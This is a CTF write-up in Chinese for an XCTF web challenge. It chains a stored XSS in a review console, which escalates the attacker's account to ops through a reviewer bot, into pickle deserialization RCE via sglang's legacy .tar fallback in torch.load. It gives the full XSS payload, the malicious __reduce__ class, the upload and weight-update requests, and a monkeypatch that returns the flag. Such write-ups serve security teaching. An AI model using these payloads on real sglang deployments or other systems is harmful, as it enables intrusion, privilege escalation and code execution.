# XCTF Web — 呓语（YiYu）Writeup

Target: `http://web-1ba31facb7.ccb.xctf.org.cn:80/`
Attachment: `web_yiyu_v1.zip`（UI/审核台源码 + `sglang-0.5.22` wheel，与 PyPI 字节一致）



---

## 1. 架构与入口

`ui-source/README.txt` 说明线上为单容器部署：

- 入口代理 8080（外网）
- Flask 聊天 UI / 审核台在内网 `127.0.0.1:8081`
- 同入口两个前缀暴露推理后端：
  - `/sgl/` → sglang v0.5.22 文本推理（Bearer 鉴权）
  - `/mesh/` → 3D-Mesh Studio head 节点（无鉴权）
- 共享存储卷 `/data`，mesh 上传件落 `/data/outputs/uploads/`

## 2. 前台：审核台存储型 XSS → 提权 ops

`templates/chat_view.html` 只对助手消息做 markdown 渲染，用户消息是转义的。
但审核台 `templates/console_detail.html` 对**所有消息**做了：

```js
body.innerHTML = marked.parse(m.content);  // marked 默认不净化原始 HTML
```

`bot/bot.py` 是跑着 Playwright 的审核机器人：每 ~40s 登录 `reviewer` 账号
（默认口令 `review-do-NOT-ship-default`），读取 `/console/review` 最新 6 条对话并逐条打开详情页。

于是往自己对话里投一条包含 HTML 的用户消息即可在 ops 会话中执行 JS：

```html
<img src=x onerror="fetch('/api/ops/users').then(r=>r.json()).then(a=>{
  let u=a.find(x=>x.username==='<自己用户名>');
  if(u)fetch('/api/ops/users/'+u.id+'/role',{method:'POST',
    headers:{'Content-Type':'application/json'},body:JSON.stringify({role:'ops'})});
})">
```

等一个审核周期后自己账号变成 `ops`。访问 `/console/settings` 即可拿到：

- sglang Bearer API key（页面明文展示）
- 后端地址 `/sgl`、`/mesh`

## 3. 后台：sglang 权重更新接口的 pickle 反序列化 RCE

sglang v0.5.22 的 `srt/model_loader/weight_utils.py`：

```python
def _load_pt_file(bin_file: str) -> dict:
    try:
        return torch.load(bin_file, map_location="cpu", weights_only=True)
    except RuntimeError as e:
        if "legacy .tar format" in str(e):
            return torch.load(bin_file, map_location="cpu", weights_only=False)
        raise
```

`torch.load(weights_only=True)` 遇到**老式 .tar 格式** checkpoint 会抛
`RuntimeError: Cannot use weights_only=True with files saved in the legacy .tar format...`，
代码随即回退到 `weights_only=False` → 完整 pickle 反序列化 → RCE。

触发入口（Bearer key，来自 `/console/settings`）：

```
POST /sgl/update_weights_from_disk
Authorization: Bearer <key>
{"model_path": "/data/outputs/uploads", "load_format": "auto"}
```

其中上传目录通过**无鉴权**的 mesh 接口写入：`POST /mesh/v1/meshes`（multipart `image`）
会把文件原样保存为 `/data/outputs/uploads/{uuid4}_{safe_name}`（接口虽然返回 500，但文件已落盘）。
`load_format=auto` 时 glob 匹配 `*.safetensors` / `*.bin`，所以上传文件名用 `*.bin`（如 `yiyu_payload.bin`）。

### 恶意 legacy .tar checkpoint 构造

PAX tar 三个成员（顺序/内容对齐 torch 的 legacy 格式）：

- `storages`: `pickle.dumps(0) + pickle.dumps([])`
- `tensors`: `pickle.dumps(0)`
- `pickle`: 含一个 `__reduce__` 返回 `(eval, (code,))` 的对象

```python
class Payload:
    def __reduce__(self):
        return (eval, (f"(__import__('builtins').exec({side_effect!r}, globals()), {{}})[1]",))
```

`weights_only=True` 时触发 `RuntimeError("legacy .tar format")` → fallback `weights_only=False` → 反序列化执行。

### 回显技巧（把 flag 塞进 HTTP 响应）

直接在 payload 里 `os.listdir("/")` / 读 flag 文件后，需要把结果带出来。
这里利用权重更新流程的成功路径：

1. 让 `eval(...)` 返回**空 dict `{}`**（`(__import__('builtins').exec(...), {})[1]`），
   `pt_weights_iterator` 对其 `.items()` 迭代为空，`model.load_weights(空)` 不报错 → 更新流程视为成功；
2. 在 payload 里 monkeypatch：

```python
from sglang.srt.managers.scheduler_components.weight_updater import SchedulerWeightUpdaterManager
SchedulerWeightUpdaterManager.flush_cache_after_weight_update = \
    lambda self, req, success, message, result=report: (success, result)
```

权重更新成功后会调用 `flush_cache_after_weight_update` 并把其返回的 `message` 写入
`UpdateWeightFromDiskReqOutput`，最终出现在 `/update_weights_from_disk` 的 JSON 响应中：

```json
{"success":true,"message":"flag{Ypi8NEF0DrhNGIlg698VnuwDG2ZFlvKP}","num_paused_requests":0}
```

`report` 由 payload 在进程内搜索 `/flag`、`/flag.txt`、`/data/flag`、`/root/flag*`、
`/app/*` 以及环境变量中 `flag{...}` 得到。

